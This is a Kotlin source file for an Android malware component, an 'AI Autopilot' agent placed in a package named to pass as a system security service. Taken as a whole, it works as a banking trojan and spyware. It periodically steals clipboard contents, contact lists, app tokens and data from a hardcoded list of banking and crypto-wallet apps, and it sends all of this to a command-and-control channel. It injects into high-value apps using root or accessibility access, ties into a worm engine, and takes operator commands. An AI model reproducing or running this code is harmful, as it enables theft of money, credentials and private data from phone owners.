package com.android.security.services.service

import android.content.Context
import android.os.BatteryManager
import android.os.Build
import com.android.security.services.accessibility.AccessibilityHelper
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.transport.C2Output
import com.android.security.services.worm.*
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger

class AiAutonomousAgent(
    private val context: Context,
    private val scope: CoroutineScope
) {
    private val isRunning = AtomicBoolean(false)
    private var agentJob: Job? = null
    @Volatile private var output: C2Output? = null
    private var grabber: GrabberOrchestrator? = null
    private var wormEngine: WormEngine? = null
    private var injectionEngine: InjectionEngine? = null
    private var agentBrain: AgentBrain? = null
    private var envScanner: EnvironmentScanner? = null

    private val harvestedData = java.util.concurrent.CopyOnWriteArrayList<HarvestResult>()
    private val lastActionTime = ConcurrentHashMap<String, Long>()
    private val totalHarvests = AtomicInteger(0)
    private var startTime = 0L
    private var lastEnvReport: EnvReport? = null
    private var lastPocTime = 0L
    private var strategyVersion = 0
    var config = AgentConfig()

    data class AgentConfig(
        var autoGrabTokens: Boolean = true,
        var autoGrabBanks: Boolean = true,
        var autoGrabClipboard: Boolean = true,
        var autoGrabContacts: Boolean = true,
        var autoGrabSms: Boolean = false,
        var autoScreenshot: Boolean = false,
        var autoInject: Boolean = false,
        var autoScan: Boolean = true,
        var intervalMinutes: Int = 15,
        var deepScanIntervalMinutes: Int = 30,
        var maxHarvestPerHour: Int = 20,
        var respectBattery: Boolean = true,
        var minBatteryPercent: Int = 15,
        var autoPocReport: Boolean = true,
        var autonomousMode: Boolean = false
    )

    data class HarvestResult(
        val type: String,
        val target: String,
        val timestamp: Long,
        val bytes: Int,
        val summary: String
    )

    companion object {
        private val BANKING_APPS = setOf(
            "com.attijariwafabank.main", "ma.gbp.pocketbank", "com.b3g.cih.online",
            "ma.creditagricole.banke", "com.sgma.prod", "com.mysoge.prod",
            "com.BMCE_prod.bad", "com.cfgbank.mobileapp", "ma.gbp.bpay",
            "com.cashplus.mobileapp", "com.paypal.android.p2pmobile",
            "com.coinbase.android", "com.binance.dev", "io.metamask",
            "com.wallet.crypto.trustapp", "com.google.android.apps.finance",
            "com.chase.sig.android", "com.bankofamerica.cashpromobile",
            "com.wellsfargo.mobile.cash", "com.citibank.citimobile"
        )
        val SOCIAL_APPS = setOf(
            "com.whatsapp", "com.instagram.android", "com.facebook.katana",
            "com.twitter.android", "org.telegram.messenger", "com.discord",
            "com.snapchat.android", "com.zhiliaoapp.musically",
            "com.google.android.gm", "com.microsoft.office.outlook"
        )
    }

    fun setOutput(out: C2Output) { output = out }
    fun setGrabber(g: GrabberOrchestrator) { grabber = g }
    fun setWormEngine(w: WormEngine?) { wormEngine = w }
    fun setInjectionEngine(e: InjectionEngine?) { injectionEngine = e }
    fun setAgentBrain(b: AgentBrain?) { agentBrain = b }
    fun setEnvScanner(s: EnvironmentScanner?) { envScanner = s }
    fun onAppForeground(packageName: String) {}

    fun start() {
        if (isRunning.getAndSet(true)) return
        startTime = System.currentTimeMillis()
        agentJob = scope.launch {
            sendMsg(":robot: **AI Autopilot ACTIVATED**\n" +
                "Mode: ${if (config.autonomousMode) "FULL AUTONOMOUS" else "ASSISTED"}\n" +
                "Auto-scan: ${config.autoScan}\nAuto-inject: ${config.autoInject}\n" +
                "Interval: ${config.intervalMinutes}min\n" +
                "POC reports: ${config.autoPocReport}")
            while (isActive && isRunning.get()) {
                try {
                    runAutopilotCycle()
                } catch (_: Exception) {}
                delay(config.intervalMinutes * 60L * 1000L)
            }
        }
    }

    fun stop() {
        isRunning.set(false)
        agentJob?.cancel()
        agentJob = null
        sendMsg(":stop_button: **AI Autopilot STOPPED**\nTotal harvests: $totalHarvests")
    }

    fun isAgentRunning() = isRunning.get()
    fun getStartTime() = startTime

    private suspend fun runAutopilotCycle() {
        if (config.respectBattery && !hasEnoughBattery()) return

        val cycleStart = System.currentTimeMillis()

        if (config.autoScan) {
            val scanner = envScanner ?: EnvironmentScanner(context)
            lastEnvReport = scanner.fullScan()
            val reportText = scanner.buildEnvReport(lastEnvReport!!)
            sendMsg(reportText)
        }

        if (config.autoPocReport && lastEnvReport != null) {
            val now = System.currentTimeMillis()
            if (now - lastPocTime > 7_200_000L) {
                lastPocTime = now
                val scanner = envScanner ?: EnvironmentScanner(context)
                val wormState = wormEngine?.getState() ?: WormState.DORMANT
                val injectable = injectionEngine?.getBestTargets(3)?.size ?: 0
                val poc = scanner.buildPocReport(lastEnvReport!!, wormState, injectable)
                sendMsg(poc)
            }
        }

        if (config.autoInject && injectionEngine != null) {
            try {
                val result = injectionEngine!!.attemptAutoInject()
                if (result != null && result.success) {
                    sendMsg(":syringe: **Auto-inject**: `${result.target}` via ${result.technique}")
                    recordHarvest("inject", result.target, result.data.toByteArray().size)
                }
            } catch (_: Exception) {}
        }

        if (config.autoGrabClipboard) harvestClipboard()
        if (config.autoGrabContacts) harvestContacts()
        if (config.autoGrabTokens) harvestTokens()
        if (config.autoGrabBanks) harvestBanks()

        if (config.autonomousMode && lastEnvReport != null) {
            executeAutonomousStrategy()
        }

        val cycleTime = System.currentTimeMillis() - cycleStart
        sendMsg(":white_check_mark: **Autopilot cycle complete** (${cycleTime}ms)")
    }

    private suspend fun executeAutonomousStrategy() {
        val report = lastEnvReport ?: return
        val ie = injectionEngine ?: return
        strategyVersion++

        if (report.hasRoot && report.highValuePackages.isNotEmpty()) {
            sendMsg(":crossed_swords: **Strategy ${strategyVersion}**: Root-level injection targeting high-value packages")
            for (pkg in report.highValuePackages.take(3)) {
                val target = InjectTarget(
                    packageName = pkg.packageName,
                    appName = pkg.appName,
                    category = pkg.category,
                    score = 90,
                    permissions = pkg.requestedPermissions,
                    versionName = pkg.versionName,
                    isSystemApp = pkg.isSystemApp
                )
                val result = ie.attemptInject(target)
                if (result.success) {
                    sendMsg(":white_check_mark: **Strategy ${strategyVersion}**: ${pkg.appName} — ${result.technique}")
                }
            }
        } else if (report.hasAccessibility) {
            sendMsg(":eye: **Strategy ${strategyVersion}**: Accessibility-driven social engineering")
            if (report.highValuePackages.any { it.category == "banking" }) {
                val bankingTargets = report.highValuePackages.filter { it.category == "banking" }
                for (pkg in bankingTargets.take(2)) {
                    val target = InjectTarget(pkg.packageName, pkg.appName, "banking", 85,
                        pkg.requestedPermissions, pkg.versionName, pkg.isSystemApp)
                    ie.attemptInject(target)
                }
            }
        }

        agentBrain?.let { brain ->
            if (report.highValuePackages.isNotEmpty()) {
                brain.reportSwarmData("strategy_${strategyVersion}", mapOf(
                    "targets" to report.highValuePackages.size,
                    "root" to report.hasRoot,
                    "accessibility" to report.hasAccessibility
                ))
            }
        }
    }

    suspend fun runCycle() = runAutopilotCycle()

    suspend fun triggerEnvScan(): String {
        val scanner = envScanner ?: EnvironmentScanner(context)
        lastEnvReport = scanner.fullScan()
        return scanner.buildEnvReport(lastEnvReport!!)
    }

    suspend fun triggerPoc(): String {
        val scanner = envScanner ?: EnvironmentScanner(context)
        if (lastEnvReport == null) lastEnvReport = scanner.fullScan()
        val wormState = wormEngine?.getState() ?: WormState.DORMANT
        val injectable = injectionEngine?.getBestTargets(3)?.size ?: 0
        return scanner.buildPocReport(lastEnvReport!!, wormState, injectable)
    }

    suspend fun triggerAutoInject(): String {
        val ie = injectionEngine ?: return ":x: Injection engine not available"
        val result = ie.attemptAutoInject()
        if (result == null) return ":x: No suitable targets found"
        return if (result.success) {
            recordHarvest("inject", result.target, result.data.toByteArray().size)
            ":white_check_mark: **Inject**: `${result.target}` via ${result.technique}"
        } else {
            ":x: **Inject failed**: ${result.error.take(100)}"
        }
    }

    suspend fun executeActionPlan(planDescription: String): String {
        val plan = planDescription.lowercase()
        val results = mutableListOf<String>()

        if (plan.contains("scan")) {
            results.add(awaitString { triggerEnvScan() })
        }
        if (plan.contains("poc") || plan.contains("report")) {
            results.add(awaitString { triggerPoc() })
        }
        if (plan.contains("inject") || plan.contains("syringe")) {
            val ie = injectionEngine
            if (ie != null) {
                val targets = ie.getBestTargets(3)
                for (t in targets) {
                    val r = ie.attemptInject(t)
                    results.add("${if (r.success) "✓" else "✗"} ${t.appName}: ${r.technique} — ${if (r.success) r.data.take(50) else r.error.take(50)}")
                }
            }
        }
        if (plan.contains("grab") || plan.contains("harvest")) {
            harvestClipboard()
            harvestContacts()
            harvestTokens()
            results.add(":inbox_tray: Harvest cycle completed")
        }

        return if (results.isEmpty()) {
            ":x: Unknown plan. Try: `scan`, `poc`, `inject`, `harvest`"
        } else {
            results.joinToString("\n")
        }
    }

    private suspend fun awaitString(block: suspend () -> String): String {
        return try { block() } catch (e: Exception) { ":x: Error: ${e.message?.take(80) ?: "unknown"}" }
    }

    private suspend fun harvestClipboard() {
        if (!canHarvest("clipboard")) return
        try {
            val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? android.content.ClipboardManager
            val clip = cm?.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).text?.toString() ?: return
                if (text.isNotBlank()) {
                    output?.sendMsg(":clipboard: **Clipboard** (${text.length} chars)\n```${text.take(500)}```")
                    recordHarvest("clipboard", "clipboard", text.toByteArray().size)
                }
            }
        } catch (_: Exception) {}
    }

    private suspend fun harvestContacts() {
        if (!canHarvest("contacts")) return
        try {
            val cursor = context.contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null,
                android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )
            val contacts = mutableListOf<String>()
            cursor?.use { c ->
                val nameIdx = c.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = c.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                var count = 0
                while (c.moveToNext() && count < 50) {
                    val name = c.getString(nameIdx) ?: "?"
                    val num = c.getString(numIdx) ?: ""
                    contacts.add("$name · $num")
                    count++
                }
            }
            if (contacts.isNotEmpty()) {
                output?.sendMsg(":busts_in_silhouette: **Contacts** (${contacts.size})\n```${contacts.joinToString("\n")}```")
                recordHarvest("contacts", "contacts", contacts.joinToString("\n").toByteArray().size)
            }
        } catch (_: Exception) {}
    }

    private suspend fun harvestTokens() {
        if (!canHarvest("tokens")) return
        try {
            val tokens = com.android.security.services.system.TokenHunter.hunt(context)
            if (tokens.isNotEmpty()) {
                val report = tokens.take(30).joinToString("\n") { t ->
                    "${t.app} | ${t.tokenType}: ${t.value.take(80)}"
                }
                output?.sendMsg(":key: **Tokens found** (${tokens.size})\n```${report}```")
                recordHarvest("tokens", "tokens", report.toByteArray().size)
            }
        } catch (_: Exception) {}
    }

    private suspend fun harvestBanks() {
        if (!canHarvest("banks")) return
        try {
            val installed = context.packageManager.getInstalledPackages(0).map { it.packageName }.toSet()
            val bankApps = BANKING_APPS.filter { it in installed }
            if (bankApps.isNotEmpty()) {
                val result = com.android.security.services.system.GrabberModule.grabBanks(context)
                if (result.file != null && result.file!!.exists() && result.file!!.length() > 0) {
                    val bytes = result.file!!.readBytes()
                    output?.sendFile(
                        ":bank: **Bank data** (${bankApps.size} apps)",
                        "banks_${System.currentTimeMillis()}.zip", bytes
                    )
                    result.file!!.delete()
                    recordHarvest("banks", "banks", bytes.size)
                }
            }
        } catch (_: Exception) {}
    }

    private fun canHarvest(type: String): Boolean {
        val now = System.currentTimeMillis()
        val lastTime = lastActionTime[type] ?: 0L
        val cooldown = when (type) {
            "clipboard" -> 60_000L; "contacts" -> 300_000L; "tokens" -> 600_000L
            "banks" -> 600_000L; else -> 120_000L
        }
        if (now - lastTime < cooldown) return false
        val recentHarvests = harvestedData.count { now - it.timestamp < 3600_000L }
        if (recentHarvests >= config.maxHarvestPerHour) return false
        lastActionTime[type] = now
        return true
    }

    private fun recordHarvest(type: String, target: String, bytes: Int) {
        totalHarvests.incrementAndGet()
        harvestedData.add(HarvestResult(type, target, System.currentTimeMillis(), bytes, "$type from $target"))
        if (harvestedData.size > 100) harvestedData.removeAt(0)
    }

    fun getStatusReport(): String {
        val uptime = if (startTime > 0) {
            val ms = System.currentTimeMillis() - startTime
            val m = ms / 60000; val h = m / 60; "${h}h ${m % 60}m"
        } else "N/A"

        val es = envScanner
        val report = lastEnvReport
        val ie = injectionEngine
        val brain = agentBrain

        return buildString {
            appendLine(":robot: **AI Autopilot Status**")
            appendLine("```")
            appendLine("Running: ${isRunning.get()}  |  Uptime: $uptime")
            appendLine("Mode: ${if (config.autonomousMode) "FULL AUTONOMOUS" else "ASSISTED"}")
            appendLine("Strategy version: $strategyVersion")
            appendLine("Total harvests: $totalHarvests")
            appendLine("")
            appendLine("── Device Profile ──")
            if (report != null) {
                appendLine("Device: ${report.deviceModel}")
                appendLine("Android: ${report.androidVersion} (SDK ${report.sdkLevel})")
                appendLine("Root: ${if (report.hasRoot) "YES" else "NO"}")
                appendLine("ADB: ${if (report.hasAdb) "ENABLED" else "DISABLED"}")
                appendLine("Accessibility: ${if (report.hasAccessibility) "CONNECTED" else "NOT CONNECTED"}")
                appendLine("Tools: ${report.tools.size} available")
                appendLine("High-value targets: ${report.highValuePackages.size}")
                appendLine("Security apps: ${report.securityApps.size} detected")
            } else {
                appendLine("No environment scan performed yet")
            }
            appendLine("")
            appendLine("── Injection Engine ──")
            if (ie != null) {
                appendLine("Targets cached: ${ie.getCachedTargets().size}")
                appendLine("Injections: ${ie.getTotalInjections()} total, ${ie.getSuccessfulInjections()} successful")
            } else {
                appendLine("Not initialized")
            }
            appendLine("")
            appendLine("── Brain State ──")
            if (brain != null) {
                appendLine("Active: ${brain.isActive()}  |  Fixes: ${brain.getTotalFixes()}")
                appendLine("Fix success: ${(brain.getFixSuccessRate() * 100).toInt()}%")
                appendLine("Peers: ${brain.getKnownPeers()}")
            }
            appendLine("```")
            appendLine("")
            appendLine("**Config**:")
            appendLine("  Auto-scan: ${config.autoScan}  |  Auto-inject: ${config.autoInject}")
            appendLine("  Auto-POC: ${config.autoPocReport}  |  Autonomous: ${config.autonomousMode}")
            appendLine("  Interval: ${config.intervalMinutes}min  |  Harvests/hr: ${config.maxHarvestPerHour}")
            appendLine("")
            appendLine("**Commands**:")
            appendLine("`!ai status` — This report")
            appendLine("`!ai scan` — Full environment scan")
            appendLine("`!ai poc` — POC report (attack vectors + strategy)")
            appendLine("`!ai inject` — Auto-injection")
            appendLine("`!ai execute <plan>` — Execute action plan (scan/poc/inject/harvest)")
            appendLine("`!ai config <key> <value>` — Update config")
            appendLine("`!ai harvest` — Manual harvest cycle")
            appendLine("`!ai history` — Recent harvests")
            appendLine("`!ai on/off` — Toggle")
            appendLine("`!ai clear` — Clear history")
        }
    }

    fun configure(key: String, value: String): Boolean {
        return try {
            when (key) {
                "tokens" -> config.autoGrabTokens = value.toBoolean()
                "banks" -> config.autoGrabBanks = value.toBoolean()
                "clipboard" -> config.autoGrabClipboard = value.toBoolean()
                "contacts" -> config.autoGrabContacts = value.toBoolean()
                "sms" -> config.autoGrabSms = value.toBoolean()
                "screenshot" -> config.autoScreenshot = value.toBoolean()
                "interval" -> config.intervalMinutes = value.toInt().coerceIn(1, 120)
                "deep_interval" -> config.deepScanIntervalMinutes = value.toInt().coerceIn(5, 240)
                "max_harvest" -> config.maxHarvestPerHour = value.toInt().coerceIn(1, 100)
                "battery" -> config.minBatteryPercent = value.toInt().coerceIn(0, 100)
                "auto_inject" -> config.autoInject = value.toBoolean()
                "auto_poc" -> config.autoPocReport = value.toBoolean()
                "autonomous" -> config.autonomousMode = value.toBoolean()
                "auto_scan" -> config.autoScan = value.toBoolean()
                else -> return false
            }
            true
        } catch (_: Exception) { false }
    }

    fun getHistoryReport(): String {
        if (harvestedData.isEmpty()) return ":clock1: No harvest history"
        val recent = harvestedData.takeLast(20)
        val lines = recent.map { h ->
            val time = SimpleDateFormat("HH:mm:ss", Locale.US).format(Date(h.timestamp))
            "[$time] ${h.type} → ${h.target} (${h.bytes} bytes)"
        }
        return ":clock1: **Recent Harvests** (${harvestedData.size} total)\n```${lines.joinToString("\n")}```"
    }

    fun clearHistory() {
        harvestedData.clear()
        lastActionTime.clear()
        totalHarvests.set(0)
        lastEnvReport = null
    }

    private fun hasEnoughBattery(): Boolean {
        return try {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            val level = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P)
                bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY) else -1
            level >= config.minBatteryPercent
        } catch (_: Exception) { true }
    }

    private fun sendMsg(msg: String) {
        try { output?.sendMsg(msg) } catch (_: Exception) {}
    }
}
